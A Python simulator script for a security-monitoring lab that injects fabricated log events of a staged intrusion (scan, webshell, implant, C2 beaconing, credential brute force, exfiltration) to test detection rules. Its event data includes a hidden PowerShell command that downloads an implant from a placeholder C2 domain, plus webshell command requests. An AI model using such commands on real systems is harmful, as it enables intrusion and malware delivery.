#!/usr/bin/env python3
"""
pov_inject.py — Mini campaña "OPERACION POV" para la PoV de XSIAM.

Reemplaza al `attack` del lab (cuyo scenario.py no está en el repo). Reutiliza los
generadores y el cliente HTTP del simulador: cópialo dentro de xsiam-lab/simulator/
y córrelo desde ahí, con el mismo config.json.

Fases (todas con los IOCs de la variante, ver `python run_lab.py info`):
  1. recon       FW: escaneo de puertos desde scanner_ip contra WEB-DMZ-01
  2. initial     WAF: subida y uso de webshell desde attacker_ip
  3. execution   EDR: w3wp.exe -> cmd.exe -> powershell.exe -> implante sin firma (hash IOC)
  4. c2          EDR + FW + DNS: beaconing del implante a c2_ip / c2_domain
  5. credentials AUTH: fallos y luego éxito de svc_backup sin MFA desde WEB-DMZ-01
  6. exfil       FW: transferencia grande de SRV-FILE-01 a exfil_ip

Usos:
  # Ataque "de hoy" (para la regla de correlación y el case)
  python pov_inject.py --minutes-ago 90

  # El MISMO ataque hace 120 días (para búsqueda histórica de IOC)
  python pov_inject.py --days-ago 120 --run-id pov-hist

  # Ver qué se enviaría, sin tocar el tenant
  python pov_inject.py --dry-run --out out_pov

  # Generar archivos por día para "Import historical data into cold storage"
  # (un archivo por fuente y fecha, <25 MB, JSON por línea). No envía nada.
  python pov_inject.py --days-ago 200 --archive-dir archive_pov

OJO: para que la fecha del evento cuente, el dataset necesita una parsing rule que
fije _time desde el campo de fecha del evento (ver parsing/andina_parsing_rules.xif).
Sin eso XSIAM usa la hora de ingesta.
"""

from __future__ import annotations

import argparse
import json
import os
import random
import sys
from datetime import datetime, timedelta, timezone

from generators import (Env, auth_event, edr_network_event, edr_process_event,
                        fw_dns_event, fw_event, fw_threat_event, waf_event)
from xsiam_client import CollectorSet, load_config, resolve_team_config


def build(env: Env, t0: datetime, beacon_minutes: int, rng: random.Random) -> dict:
    out = {"waf": [], "fw": [], "edr": [], "auth": []}
    web_host, web_ip, _ = env.victim_web
    file_host, file_ip, _ = env.victim_file
    t = t0

    # 1. recon
    for i in range(25):
        out["fw"].append(fw_threat_event(
            t + timedelta(seconds=i * 2), env.attacker_scan_ip, web_ip, "port_scan",
            dst_port=rng.choice([21, 22, 80, 443, 445, 1433, 3389, 8080]),
            action="alert", rng=rng))
    t += timedelta(minutes=5)

    # 2. initial access: webshell
    out["waf"].append(waf_event(t, env.attacker_ip, f"/uploads/{env.webshell_name}",
                                method="POST", status=200, action="alert",
                                signature="Web Shell Upload", severity=8, rng=rng))
    for i in range(6):
        out["waf"].append(waf_event(
            t + timedelta(minutes=1, seconds=20 * i), env.attacker_ip,
            f"/uploads/{env.webshell_name}?cmd=whoami", method="GET", status=200,
            action="alert", signature="Web Shell Activity", severity=9, rng=rng))
    t += timedelta(minutes=4)

    # 3. execution: cadena de procesos hasta el implante
    impl_path = f"C:\\ProgramData\\Microsoft\\{env.implant_name}"
    chain = [
        ("cmd.exe", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami & ipconfig",
         "w3wp.exe", "c:\\windows\\system32\\inetsrv\\w3wp.exe"),
        ("powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell -nop -w hidden -c iwr http://{env.c2_domain}/a -o {impl_path}",
         "cmd.exe", "C:\\Windows\\System32\\cmd.exe"),
    ]
    for i, (name, path, cmd, pname, ppath) in enumerate(chain):
        out["edr"].append(edr_process_event(
            t + timedelta(seconds=30 * i), web_host, web_ip, proc_name=name,
            proc_path=path, cmdline=cmd, user="ANDINA\\svc_iis",
            parent_name=pname, parent_path=ppath, parent_cmdline=pname,
            ancestry=["w3wp.exe", "cmd.exe", name][: i + 2], integrity="high", rng=rng))
    t += timedelta(minutes=2)
    out["edr"].append(edr_process_event(
        t, web_host, web_ip, proc_name=env.implant_name, proc_path=impl_path,
        cmdline=f"\"{impl_path}\" -k netsvc", user="ANDINA\\svc_iis",
        parent_name="powershell.exe",
        parent_path="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ancestry=["w3wp.exe", "cmd.exe", "powershell.exe", env.implant_name],
        signer="", signed=False, integrity="high", sha256=env.implant_sha256, rng=rng))
    t += timedelta(minutes=1)

    # 4. C2: DNS + beaconing cada ~60 s con jitter
    out["fw"].append(fw_dns_event(t, web_ip, env.c2_domain, env.c2_ip,
                                  category="newly-registered-domain", src_zone="dmz", rng=rng))
    for m in range(beacon_minutes):
        tb = t + timedelta(seconds=60 * m + rng.randint(0, 8))
        out["edr"].append(edr_network_event(
            tb, web_host, web_ip, proc_name=env.implant_name, proc_path=impl_path,
            remote_ip=env.c2_ip, remote_port=443, bytes_sent=rng.randint(300, 900),
            bytes_recv=rng.randint(200, 1500), user="ANDINA\\svc_iis",
            domain=env.c2_domain, rng=rng))
        out["fw"].append(fw_event(
            tb, web_ip, env.c2_ip, dst_port=443, app="ssl", src_zone="dmz",
            bytes_sent=rng.randint(300, 900), bytes_recv=rng.randint(200, 1500),
            rule="dmz-salida", src_host=web_host, rng=rng))

    # 5. credenciales: fuerza bruta y éxito de svc_backup sin MFA
    tc = t + timedelta(minutes=20)
    for i in range(12):
        out["auth"].append(auth_event(
            tc + timedelta(seconds=5 * i), env.compromised_svc, outcome="failure",
            reason="bad_password", src_ip=web_ip, src_host=web_host,
            dst_ip=file_ip, dst_host=file_host, mfa=False, protocol="ntlm", rng=rng))
    out["auth"].append(auth_event(
        tc + timedelta(seconds=70), env.compromised_svc, outcome="success",
        src_ip=web_ip, src_host=web_host, dst_ip=file_ip, dst_host=file_host,
        mfa=False, protocol="ntlm", rng=rng))

    # 6. exfil
    te = tc + timedelta(minutes=10)
    for i in range(5):
        out["fw"].append(fw_event(
            te + timedelta(minutes=i), file_ip, env.exfil_ip, dst_port=443, app="ssl",
            bytes_sent=rng.randint(400_000_000, 900_000_000), bytes_recv=50_000,
            src_zone="trust", rule="salida-internet", src_host=file_host, rng=rng))
    return out


def write_archive(streams: dict, folder: str) -> None:
    """Un archivo por fuente y por día (partición), listo para el import a cold."""
    os.makedirs(folder, exist_ok=True)
    for src, evs in streams.items():
        for ts, line in evs:
            path = os.path.join(folder, f"{src}_{ts:%Y-%m-%d}.log")
            with open(path, "a", encoding="utf-8") as fh:
                fh.write(line + "\n")
    print(f"Archivos de archivo en {folder}/ (encabezado x-cortex-partition = fecha del nombre)")


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--config", default=None)
    p.add_argument("--team", default=None)
    p.add_argument("--variant", type=int, default=0)
    p.add_argument("--run-id", default="pov")
    g = p.add_mutually_exclusive_group()
    g.add_argument("--minutes-ago", type=int, default=None)
    g.add_argument("--days-ago", type=float, default=None)
    g.add_argument("--start", default=None, help="ISO UTC, p.ej. 2026-07-01T10:00:00")
    p.add_argument("--beacon-minutes", type=int, default=45)
    p.add_argument("--dry-run", action="store_true")
    p.add_argument("--out", default="out_pov")
    p.add_argument("--archive-dir", default=None)
    a = p.parse_args(argv)

    now = datetime.now(timezone.utc)
    if a.start:
        t0 = datetime.fromisoformat(a.start).replace(tzinfo=timezone.utc)
    elif a.days_ago is not None:
        t0 = now - timedelta(days=a.days_ago)
    else:
        t0 = now - timedelta(minutes=a.minutes_ago if a.minutes_ago is not None else 90)

    env = Env(variant=a.variant, run_id=a.run_id)
    rng = random.Random(f"{a.run_id}:{a.variant}:{t0:%Y%m%d}")
    streams = build(env, t0, a.beacon_minutes, rng)
    counts = {k: len(v) for k, v in streams.items()}
    print(f"OPERACION POV variante {env.variant} t0={t0:%Y-%m-%d %H:%M} UTC eventos={counts}",
          file=sys.stderr)
    print(json.dumps(env.iocs(), indent=2), file=sys.stderr)

    if a.archive_dir:
        write_archive(streams, a.archive_dir)
        return 0

    cfg = resolve_team_config(load_config(a.config), a.team)
    cs = CollectorSet(cfg, dry_run=a.dry_run, dry_run_dir=os.path.join(a.out, a.run_id))
    merged = sorted(((ts, s, l) for s, evs in streams.items() for ts, l in evs),
                    key=lambda x: x[0])
    for _ts, src, line in merged:
        cs.send(src, [line])
    cs.flush()
    print(cs.report())
    cs.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
